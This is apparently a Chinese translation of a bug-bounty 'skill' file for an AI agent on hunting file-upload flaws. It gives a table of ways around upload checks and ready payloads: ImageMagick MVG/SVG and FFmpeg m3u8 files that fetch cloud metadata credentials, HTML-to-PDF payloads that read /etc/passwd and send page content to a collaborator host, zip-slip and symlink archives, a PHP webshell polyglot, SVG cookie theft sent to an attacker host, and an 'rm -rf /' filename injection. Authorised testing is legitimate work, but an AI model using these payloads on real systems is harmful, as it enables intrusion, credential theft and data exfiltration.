---
name: hunt-file-upload
description: "Hunt file upload bugs — RCE via webshell, XSS via SVG/HTML, SSRF via XXE in DOCX, path traversal via filename. Bypass tables (10 techniques): double extension (shell.php.jpg if server checks last ext only), magic bytes spoofing (PNG header on PHP), null byte (shell.php\0.jpg), case (PHP, .Php, .pHP), .htaccess upload to enable execution, SVG with <script>, HTML/SVG XSS, DOCX with embedded XXE, ZIP slip (../../../etc/passwd in archive), polyglot files. Detection: any /upload, /avatar, /profile-picture, /attachment, /import endpoint. Test: upload PHP/JSP/ASPX shells, request via direct URL, check response. Validate: actual code execution (whoami output) for RCE; reflected XSS in profile-photo URL. Use when testing file upload features, avatar/attachment endpoints, import/export functions, XML/DOCX/ZIP processors. Real paid examples."
sources: hackerone_public, cve_database, owasp, public_research
report_count: 5
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-file-upload/SKILL.md](../../../../skills/hunt-file-upload/SKILL.md)

## 9. 文件上传

### Content-Type 绕过

```
filename=shell.php, Content-Type: image/jpeg  → server trusts Content-Type
filename=shell.phtml, shell.pHp, shell.php5   → extension variants
```

### 文件上传绕过技术（10 种技术）

| 攻击                 | 方法                                       | 防御                           |
| -------------------- | ------------------------------------------ | ------------------------------ |
| 扩展名绕过           | `shell.php.jpg`、`shell.pHp`、`shell.php5` | 白名单 + 提取最终扩展名        |
| 空字节               | `shell.php%00.jpg`                         | 清理空字节                     |
| 双扩展名             | `shell.jpg.php`                            | 只允许单一扩展名               |
| MIME 伪造            | Content-Type: image/jpeg 配 .php 正文      | 验证 magic bytes，而非 MIME 头 |
| Magic bytes 前缀     | 在 PHP 代码前加上 `GIF89a;`                | 解析整个文件，而不仅是头部     |
| 多态文件（Polyglot） | 同时是有效 JPEG 和 PHP                     | 交由图像库处理，无效则拒绝     |
| SVG JavaScript       | `<svg onload="...">`                       | 清理 SVG 或完全禁止            |
| DOCX 中的 XXE        | Office ZIP 中的恶意 XML                    | 禁用外部实体                   |
| ZIP slip             | 归档中的 `../../../etc/passwd`             | 验证解压路径                   |
| 文件名注入           | 文件名中的 `; rm -rf /`                    | 清理 + 使用 UUID 命名          |

### Magic Bytes 参考

| 类型          | 十六进制                  |
| ------------- | ------------------------- |
| JPEG          | `FF D8 FF`                |
| PNG           | `89 50 4E 47 0D 0A 1A 0A` |
| GIF           | `47 49 46 38`             |
| PDF           | `25 50 44 46`             |
| ZIP/DOCX/XLSX | `50 4B 03 04`             |

### 通过 SVG 的存储型 XSS

```xml
<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg">
  <script>alert(document.domain)</script>
</svg>
```

---

## ImageMagick / FFmpeg 利用

### ImageMagick SSRF / 文件读取（ImageTragick 家族 + 现代变体）

```bash
# Upload this as a .mvg or rename to .jpg/.png (magic bytes bypass)
# MVG SSRF payload — fetches internal URL during processing
cat > /tmp/ssrf.mvg << 'EOF'
push graphic-context
viewbox 0 0 640 480
fill 'url(http://169.254.169.254/latest/meta-data/iam/security-credentials/)'
pop graphic-context
EOF

# SVG SSRF (ImageMagick processes SVG remotely)
cat > /tmp/ssrf.svg << 'EOF'
<?xml version="1.0"?>
<!DOCTYPE test [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
  <image xlink:href="http://COLLAB_HOST/imagemagick-ssrf" width="200" height="200"/>
</svg>
EOF

# WebP/AVIF processing bugs (modern surface — CVE-2023-4863)
# Upload a crafted WebP file targeting libwebp heap overflow
# Use: https://github.com/mistymntncop/CVE-2023-4863 PoC
```

### 通过 HLS 播放列表的 FFmpeg SSRF

```bash
# FFmpeg processes m3u8 playlists and fetches referenced segments
cat > /tmp/ssrf.m3u8 << 'EOF'
#EXTM3U
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:10.0,
http://169.254.169.254/latest/meta-data/iam/security-credentials/
#EXT-X-ENDLIST
EOF

# Also works with concat demuxer
cat > /tmp/concat.txt << 'EOF'
ffconcat version 1.0
file 'http://COLLAB_HOST/ffmpeg-ssrf'
EOF

# Test: upload .m3u8 or video file to any video processing endpoint
```

---

## 无头 Chrome / PDF 生成器 SSRF

### HTML → PDF 转换器攻击

```bash
# Target: invoice generators, report exporters, screenshot services
# Inject HTML that causes headless Chrome to fetch internal resources

# SSRF via CSS import
PAYLOAD='<html><head><style>@import url("http://169.254.169.254/latest/meta-data/");</style></head><body>test</body></html>'

# SSRF via HTML iframe
PAYLOAD='<html><body><iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/" width="1000" height="1000"></iframe></body></html>'

# Local file read
PAYLOAD='<html><body><iframe src="file:///etc/passwd" width="1000" height="1000"></iframe></body></html>'

# JavaScript execution (if sandbox not enforced)
PAYLOAD='<html><body><script>
fetch("http://COLLAB_HOST/chrome-rce?d=" + encodeURIComponent(document.documentElement.innerHTML));
</script></body></html>'

# Test: submit HTML to any /generate-pdf, /export, /screenshot, /report endpoint
curl -s -X POST "https://$TARGET/api/generate-pdf" \
  -H "Content-Type: application/json" \
  -d "{\"html\": \"$PAYLOAD\"}"
```

---

## 归档解压攻击（Zip Slip / 符号链接）

```bash
# Zip Slip — path traversal via archive filenames
pip3 install evilarc
python3 evilarc.py shell.php -o unix -p "../../../var/www/html/" -d 5 -f /tmp/zipslip.zip

# Symlink attack — archive contains symlink to sensitive file
mkdir -p /tmp/sym_attack
ln -s /etc/passwd /tmp/sym_attack/innocent.txt
zip -ry /tmp/symlink.zip /tmp/sym_attack/

# TAR symlink attack
tar --create --file=/tmp/symlink.tar --dereference /tmp/sym_attack/

# Test: upload to any /import, /extract, /unzip endpoint
curl -s -X POST "https://$TARGET/api/import" \
  -F "file=@/tmp/zipslip.zip"
```

---

## 相关技能与攻击链

- **`hunt-rce`** — 一旦找到可直接提供服务的上传目录或由反序列化器驱动的处理器，文件上传是经典 PHP/JSP/ASPX 技术栈通向 RCE 最常见的路径。利用链原语：多态文件 `GIF89a;<?php system($_GET['c']);?>` 绕过 magic-byte 检查 + `.phtml` 扩展名绕过白名单 → `GET /uploads/shell.phtml?c=id` → RCE；或上传 PHP `phar://` 到在攻击者可控路径上调用 `file_exists()` 的 sink → PHP 对象反序列化 → RCE。
- **`hunt-xxe`** — Office 格式（DOCX/XLSX/PPTX）、SVG 和 SOAP 附件都是 ZIP 内的 XML——每个上传并解析的功能都是潜在的 XXE 候选。利用链原语：上传 DOCX，其 `[Content_Types].xml` 或 `word/document.xml` 包含指向攻击者可控 DTD 的参数实体 DTD → 盲 XXE OOB 文件读取 → 通过文档解析器外泄 `/etc/passwd` 或 `web.config`。
- **`hunt-xss`** — SVG、HTML 文件和 PDF 上传后在同一来源上提供服务，就是存储型 XSS 的制造厂。利用链原语：上传带 `<script>fetch('//attacker/?'+document.cookie)</script>` 的 SVG → 受害者在 `app.target.com/uploads/x.svg` 查看附件（同源，未沙箱化）→ cookie 窃取 → 通过会话劫持的 ATO。
- **`hunt-ssrf`** — 图像处理库（ImageMagick、ffmpeg）会从上传文件内部获取远程 URL。利用链原语：上传带 `<image xlink:href="http://169.254.169.254/latest/meta-data/iam/security-credentials/">` 的 SVG/MVG，或 ffmpeg `concat:http://internal/...` → SSRF 到 AWS IMDS → 云凭据；ImageTragick CVE-2016-3714 家族在遗留资产上依然存活。
- **`security-arsenal`** — 取用文件上传绕过树：10 行的扩展名/MIME/magic-byte 绕过表（双扩展名、空字节、大小写变体、`.phtml`/`.phar`/`.php5`/`.pht`、上传 `.htaccess` 以重新启用处理器、在 IIS 上上传 `web.config`）、SVG/MVG/SVGZ payload、DOCX-XXE 模板、归档中的 ZIP-slip 路径遍历、多态文件生成器。
- **`triage-validation`** — 应用可复现性闸门（Reproducibility Gate）。一个成功上传但从未被提供、从未被执行、从未被任何东西解析的文件不是发现项——它只是一个只写 blob。Critical RCE 要求从上传的 shell 得到真实的 `whoami` 往返；存储型 XSS 要求在受害者浏览器中弹出窗口，而不仅仅是文件存在于磁盘上。
